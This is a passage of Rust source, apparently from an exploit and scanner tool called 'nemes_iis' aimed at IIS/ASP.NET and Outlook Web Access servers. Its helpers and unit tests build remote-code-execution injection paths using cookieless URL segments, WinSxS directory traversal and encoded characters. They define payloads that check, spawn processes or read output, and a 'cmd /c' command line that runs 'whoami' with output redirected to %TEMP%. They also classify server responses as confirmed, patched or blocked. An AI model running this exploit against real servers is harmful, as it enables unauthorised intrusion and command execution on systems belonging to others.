        let payload = payload.trim().to_owned();
        if host.is_empty() || payload.is_empty() {
            continue;
        }
        out.push((host, payload));
    }
    out
}

/// `https://a.b:8080/x` → `a.b:8080`。
pub(crate) fn normalize_host(raw: &str) -> String {
    let mut value = raw.trim();
    if let Some(index) = value.find("://") {
        value = &value[index + 3..];
    }
    if let Some(index) = value.find(['/', '?', '#']) {
        value = &value[..index];
    }
    let lowered = value.to_ascii_lowercase();
    // IPv6 字面量保留 "[::1]:8080" 形态，主机名去掉多余方括号。
    if lowered.starts_with('[')
        && let Some(end) = lowered.find(']')
    {
        let host = &lowered[1..end];
        let rest = lowered[end + 1..].trim();
        return format!("{host}{rest}");
    }
    lowered.trim_matches(|c| c == '[' || c == ']').to_owned()
}

/// 核对条目与结果主机是否匹配：条目不带端口时匹配同主机任意端口。
pub(crate) fn host_matches(result_host: &str, entry_host: &str) -> bool {
    let result_host = result_host
        .trim_start_matches('[')
        .trim_end_matches(']')
        .to_ascii_lowercase();
    if result_host == entry_host {
        return true;
    }
    if entry_host.contains(':') {
        return false;
    }
    let result_name = result_host
        .rsplit_once(':')
        .map(|(name, _)| name)
        .unwrap_or(&result_host);
    result_name == entry_host
}

/// 供测试与展示：确认注入行里没有会被客户端改写的字符组合。
#[cfg(test)]
pub(crate) fn injection_preview(app_path: &str, dir: &str, dots: usize) -> String {
    executable_injection(app_path, "0123456789abcdef", dir, dots)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::nemes_iis::raw::Response;

    fn response(status: u16, headers: &[(&str, &str)], body: &str) -> Response {
        Response {
            status_line: format!("HTTP/1.1 {status} X"),
            status,
            headers: headers
                .iter()
                .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
                .collect(),
            header_raw: headers
                .iter()
                .map(|(k, v)| format!("{k}: {v}\r\n"))
                .collect(),
            body: body.as_bytes().to_vec(),
            request_line_len: 512,
            ..Response::default()
        }
    }

    #[test]
    fn canary_and_marker_are_the_only_confirmation_paths() {
        let (status, message) =
            classify_injection(&response(200, &[(CANARY_HEADER, "abc123")], "ok"), "abc123");
        assert_eq!(status, STATUS_CONFIRMED);
        assert!(message.contains("abc123"));

        let (status, _) =
            classify_injection(&response(200, &[], "<p>NEMESIIS-RCE:WEB01</p>"), "abc123");
        assert_eq!(status, STATUS_CONFIRMED);

        // canary 不匹配、也没有标记时不能算确认。
        let (status, _) =
            classify_injection(&response(200, &[(CANARY_HEADER, "other")], "ok"), "abc123");
        assert_eq!(status, STATUS_PATCHED);
    }

    #[test]
    fn error_and_block_pages_are_not_confirmed() {
        let (status, _) = classify_injection(&response(500, &[], "Compilation Error"), "");
        assert_eq!(status, STATUS_SUSPECT);
        let (status, _) = classify_injection(&response(500, &[], "generic"), "");
        assert_eq!(status, STATUS_SUSPECT);
        let (status, _) = classify_injection(&response(404, &[], "not found"), "n");
        assert_eq!(status, STATUS_PATCHED);
        let (status, _) = classify_injection(
            &response(403, &[("Server", "mod_security")], "Request rejected"),
            "n",
        );
        assert_eq!(status, STATUS_BLOCKED);
        // 500 上的标记仍然算确认：执行证据优先。
        let (status, _) = classify_injection(&response(500, &[], "NEMESIIS-RCE:HOST1"), "n");
        assert_eq!(status, STATUS_CONFIRMED);
    }

    #[test]
    fn payloads_fit_the_default_segment_limit_and_techniques_differ() {
        for kind in [PayloadKind::Check, PayloadKind::Spawn, PayloadKind::Read] {
            let decoded = payload_segment(kind, true, "0123456789abcdef");
            assert!(
                decoded.chars().count() <= 260,
                "{kind:?} 解码后 {} 字符，超过默认段上限",
                decoded.chars().count()
            );
        }
        let universal = build_injection_path(
            Technique::Universal,
            "/owa/auth/",
            "/owa/auth/default.aspx",
            "amd64_test",
            PayloadKind::Check,
            "0123456789abcdef",
            8,
            260,
        )
        .unwrap();
        assert!(universal.starts_with("/owa/auth/(X(A))/"));
        assert!(universal.contains("/Windows/WinSxS/amd64_test/default.aspx/"));

        let cookieless = build_injection_path(
            Technique::PageCookieless,
            "/owa/auth/",
            "/owa/auth/default.aspx",
            "amd64_test",
            PayloadKind::Check,
            "0123456789abcdef",
            8,
            260,
        )
        .unwrap();
        assert!(cookieless.contains("(X(A))/"));
        assert!(cookieless.contains("/default.aspx/"));
        assert!(!cookieless.contains("WinSxS"));

        let page = build_injection_path(
            Technique::Page,
            "/owa/auth",
            "/owa/auth/default.aspx",
            "amd64_test",
            PayloadKind::Check,
            "0123456789abcdef",
            8,
            260,
        )
        .unwrap();
        assert!(page.contains("/..%20/"));
        assert!(!page.contains("(X(A))"));

        // 解码后的段长度超过上限时直接报错，而不是发出一个必被拒绝的请求。
        assert!(
            build_injection_path(
                Technique::Universal,
                "/",
                "/",
                "amd64_test",
                PayloadKind::Check,
                "0123456789abcdef",
                8,
                40,
            )
            .is_err()
        );
        // page 技术补足到 250 字符，段上限更低时同样拒绝。
        assert!(
            build_injection_path(
                Technique::Page,
                "/app",
                "/app/default.aspx",
                "amd64_test",
                PayloadKind::Check,
                "0123456789abcdef",
                8,
                200,
            )
            .is_err()
        );
        assert!(
            build_injection_path(
                Technique::Page,
                "/app",
                "/app/default.aspx",
                "amd64_test",
                PayloadKind::Check,
                "0123456789abcdef",
                8,
                250,
            )
            .is_ok()
        );
    }

    #[test]
    fn full_relative_page_path_is_used_verbatim() {
        let dir = "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/default.aspx";
        let path = build_injection_path(
            Technique::Universal,
            "/",
            "/",
            dir,
            PayloadKind::Check,
            "0123456789abcdef",
            8,
            260,
        )
        .unwrap();
        assert!(path.contains(&format!("/{dir}/")));
        let (_, rest) = path.split_once('?').unwrap();
        assert_eq!(rest.matches("\\..").count(), 1 + 8 + 4 + 1);
        assert_eq!(short_winsxs(dir), "amd64 4.0.14305.0");
    }

    #[test]
    fn exec_command_line_carries_output_redirection_and_end_marker() {
        let command = "whoami";
        let cmdline =
            format!("/c ({command}) > %TEMP%\\o 2> %TEMP%\\e & echo {END_MARKER}>>%TEMP%\\o");
        assert!(cmdline.contains("%TEMP%\\o"));
        assert!(cmdline.contains("%TEMP%\\e"));
        assert!(cmdline.contains(END_MARKER));
        let text = decode_console("iis\\apppool\r\nNEMESIIS-END".as_bytes());
        assert!(text.contains("NEMESIIS-END"));
    }

    #[test]
    fn injection_path_carries_expected_shape_and_no_bare_backslash_in_url() {
        let path = injection_preview("/owa/auth/", &WIN_SXS_DIRS[0], 8);
        assert!(path.starts_with("/owa/auth/(X(A))/:%E2%80%9D,1)"));
        assert!(path.contains("%23If%20P=0"));
        assert!(path.contains("%E2%80%A8"));
        assert_eq!(path.matches("/...").count(), 8);
        assert!(path.contains("/Windows/WinSxS/amd64_netfx4-"));
        assert!(path.contains("/default.aspx/"));
        assert!(path.contains("?x"));
        // 反斜杠只出现在 ? 之后的 PathInfo 段
        let (url_part, rest) = path.split_once('?').unwrap();
        assert!(!url_part.contains('\\'));
        assert_eq!(rest.matches("\\..").count(), 1 + 8 + 4 + 1);
        assert_eq!(short_winsxs(&WIN_SXS_DIRS[0]), "amd64 4.0.14305.0");
    }

    #[test]
    fn version_lines_and_host_matching_follow_the_reference_rules() {
        let lines = parse_version_lines(
            "# comment\nhttps://a.example.com:8443/x\t4.8.4813.0\na.example.com  528372\n[::1]:8080 release=528372\n\nbroken\n",
        );
        assert_eq!(lines.len(), 3);
        assert_eq!(lines[0].0, "a.example.com:8443");
        assert_eq!(lines[1].1, "528372");
        assert_eq!(lines[2].0, "::1:8080");
        assert!(host_matches("a.example.com:8080", "a.example.com"));
        assert!(!host_matches("a.example.com:8080", "a.example.com:443"));
        assert!(host_matches("a.example.com:8080", "a.example.com:8080"));
    }

    #[test]
    fn template_dump_matches_the_real_request_shape() {
        let dump = template_dump("TARGET-HOST", "/Default.aspx", 8, &[]);
        assert!(dump.starts_with("GET /(X(A))/"));
        assert!(dump.contains("Host: TARGET-HOST\r\n"));
        assert!(dump.ends_with("Connection: close\r\n\r\n"));
        let line = dump
            .lines()
            .next()
            .unwrap()
            .trim_end_matches("\r")
            .trim_end_matches(" HTTP/1.1")
            .trim_start_matches("GET ");
        // 占位 canary 与真实 canary 等长，且与实际注入使用同一个应用前缀，长度必须一致。
        let (app_path, _) = split_app_file("/Default.aspx");
        let real = executable_injection(&app_path, &"a".repeat(NONCE_HEX_LEN), &WIN_SXS_DIRS[0], 8);
        assert_eq!(line.len(), real.len());
        let summary = template_summary("TARGET-HOST", "/Default.aspx", 8, &[]);
        assert_eq!(summary["winsxs_total"], 51);
        assert_eq!(summary["request_line_len"], real.len());
    }

    #[test]
    fn every_winsxs_candidate_is_plausible() {
        assert_eq!(WIN_SXS_DIRS.len(), 51);
        for dir in WIN_SXS_DIRS.iter() {
            assert!(dir.contains("-aspnet_webadmin_"));
            assert!(dir.contains("_none_"));
            assert!(
                crate::nemes_iis::parse_version(dir.rsplit('_').next().unwrap_or("")).is_none()
            );
        }
    }

    #[test]
    fn default_candidates_cover_modern_legacy_and_arm64() {
        for expected in [
            "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
            "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
            "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
        ] {
            assert!(
                WIN_SXS_DIRS.iter().any(|dir| dir == expected),
                "缺少默认候选 {expected}"
            );
        }
    }
}
